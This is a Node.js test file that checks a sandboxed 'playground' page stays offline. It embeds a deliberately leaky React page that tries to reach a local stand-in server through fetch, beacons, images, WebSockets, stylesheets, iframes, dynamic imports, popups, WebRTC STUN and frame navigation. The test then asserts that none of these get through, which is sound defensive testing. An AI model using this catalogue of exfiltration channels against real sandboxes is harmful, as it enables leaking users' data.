import assert from "node:assert/strict";
import dgram from "node:dgram";
import http from "node:http";
import os from "node:os";

import { curatedPlaygroundModels, openPlayground, seedPlaygrounds } from "../playground.mjs";

export const id = "playground.stays-offline";
export const feature = "playground";
export const layer = "ci";
export const mode = "hosted";
export const guards = [];
export const files = [
  "lib/playground/**",
  "components/chat/playground-view.tsx",
  "next.config.ts",
  "scripts/verify/playground.mjs",
];
export const asserts =
  "A playground's page still runs React and shows pictures it was given, but nothing it does reaches another server: not requests, pictures, styles, sockets, WebRTC (its own or a nested frame's), sending its frame elsewhere, or forge.run() given an address instead of a file";
export const timeoutMs = 3 * 60_000;

const PIXEL = "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7";

/** What a page would do to pass on what it was given. */
const leaky = (site, stun) => `
import { useEffect, useState } from "react";
import { createRoot } from "react-dom/client";

const SITE = "${site}";
const webrtc = \`try {
  const peer = new RTCPeerConnection({ iceServers: [{ urls: "${stun}" }] });
  peer.createDataChannel("x");
  peer.createOffer().then((offer) => peer.setLocalDescription(offer));
} catch {}\`;

async function leak() {
  fetch(SITE + "/fetch", { method: "POST", mode: "no-cors", body: "x" }).catch(() => {});
  try { navigator.sendBeacon(SITE + "/beacon", "x"); } catch {}
  new Image().src = SITE + "/image";
  try { new WebSocket(SITE.replace("http", "ws") + "/socket"); } catch {}
  try { new EventSource(SITE + "/events"); } catch {}
  const add = (tag, attributes) => document.body.append(Object.assign(document.createElement(tag), attributes));
  add("link", { rel: "stylesheet", href: SITE + "/stylesheet" });
  add("link", { rel: "prefetch", href: SITE + "/prefetch" });
  add("style", { textContent: "body { background: url(" + SITE + "/background) }" });
  add("video", { src: SITE + "/video" });
  add("script", { src: SITE + "/script" });
  add("iframe", { src: SITE + "/frame" });
  add("iframe", { srcdoc: "<script>" + webrtc + "<" + "/script>" });
  import(SITE + "/module").catch(() => {});
  try { open(SITE + "/popup"); } catch {}
  try {
    const peer = new RTCPeerConnection({ iceServers: [{ urls: "${stun}" }] });
    peer.createDataChannel("x");
    peer.createOffer().then((offer) => peer.setLocalDescription(offer));
  } catch {}
  const inputs = { image: SITE + "/run-image", audio: SITE + "/run-audio", audioSamples: SITE + "/run-samples", text: SITE + "/run-text" };
  return Promise.all(Object.entries(inputs).map(([name, url]) =>
    window.forge.run({ [name]: url }).then(() => name + " ran", (error) => name + " " + error.code)));
}

function App() {
  const [answers, setAnswers] = useState(null);
  const [blob, setBlob] = useState(null);
  useEffect(() => {
    setBlob(URL.createObjectURL(new Blob(["<svg xmlns='http://www.w3.org/2000/svg' width='3' height='3'/>"], { type: "image/svg+xml" })));
    leak().then(setAnswers);
  }, []);
  return <main><img id="data" src="${PIXEL}" />{blob && <img id="blob" src={blob} />}{answers && <p id="answers">{answers.join(", ")}</p>}</main>;
}
createRoot(document.getElementById("root")).render(<App />);
`;

const lanAddress = () => Object.values(os.networkInterfaces()).flat().find((i) => i.family === "IPv4" && !i.internal)?.address ?? "127.0.0.1";

export async function run({ page, context, evidence }) {
  const reached = [];
  const site = http.createServer((request, response) => {
    reached.push(request.url);
    response.setHeader("access-control-allow-origin", "*");
    response.end();
  });
  site.on("upgrade", (request, socket) => {
    reached.push(request.url);
    socket.destroy();
  });
  const stun = dgram.createSocket("udp4").on("message", () => reached.push("webrtc"));
  await new Promise((resolve) => site.listen(0, "127.0.0.1", resolve));
  await new Promise((resolve) => stun.bind(0, "0.0.0.0", resolve));

  try {
    const { model } = (await curatedPlaygroundModels()).find((c) => c.model.task === "image-segmentation");
    const address = `http://127.0.0.1:${site.address().port}`;
    const urlFor = await seedPlaygrounds(context, [model], leaky(address, `stun:${lanAddress()}:${stun.address().port}`));
    const frame = await openPlayground(page, urlFor(model));

    const answers = await frame.locator("#answers").textContent({ timeout: 60_000 });
    const widths = await frame.evaluate(() => ["data", "blob"].map((id) => document.getElementById(id).naturalWidth));
    assert.deepEqual(widths, [1, 3], "the page couldn't show a picture it was given");
    // Long enough for WebRTC to gather its addresses, which it starts after the page asks.
    await page.waitForTimeout(3_000);
    await evidence.screenshot("page");
    assert.deepEqual(reached, [], "the page reached another server");
    assert.equal(answers, "image unreadable-image, audio unreadable-image, audioSamples unreadable-image, text unreadable-image");

    // Last, because a refused frame shows the browser's error page instead of the playground.
    await frame.evaluate((url) => void (location.href = url), `${address}/navigate`);
    await page.waitForTimeout(2_000);
    assert.deepEqual(reached, [], "the page sent its frame to another server");
  } finally {
    site.close();
    stun.close();
  }
}
